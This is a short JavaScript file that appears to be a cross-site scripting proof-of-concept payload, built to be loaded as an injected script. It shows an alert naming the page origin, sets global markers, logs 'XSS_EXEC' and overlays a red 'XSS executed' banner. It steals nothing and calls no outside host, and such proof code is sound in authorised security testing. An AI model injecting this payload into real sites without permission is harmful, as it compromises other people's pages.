(function () {
  var script = document.currentScript;

  alert('XSS on ' + location.origin + '\nscript: ' + (script ? script.src : 'unknown'));

  document.documentElement.setAttribute('data-xss', '1');
  window.__xss = true;
  window.__xssInfo = {
    origin: location.origin,
    script: script ? script.src : null,
    time: Date.now()
  };

  console.log('XSS_EXEC', location.origin, window.__xssInfo.script);

  function mark() {
    var box = document.createElement('div');
    box.id = 'xss-proof';
    box.textContent = 'XSS executed on ' + location.origin + ' — payload: ' + window.__xssInfo.script;
    box.style.cssText = 'position:fixed;z-index:2147483647;top:0;left:0;right:0;'
      + 'background:#b00020;color:#fff;font:16px/1.5 monospace;padding:12px;'
      + 'text-align:center;box-shadow:0 2px 8px #0006';
    document.documentElement.appendChild(box);
  }
  if (document.body) mark(); else document.addEventListener('DOMContentLoaded', mark);
})();
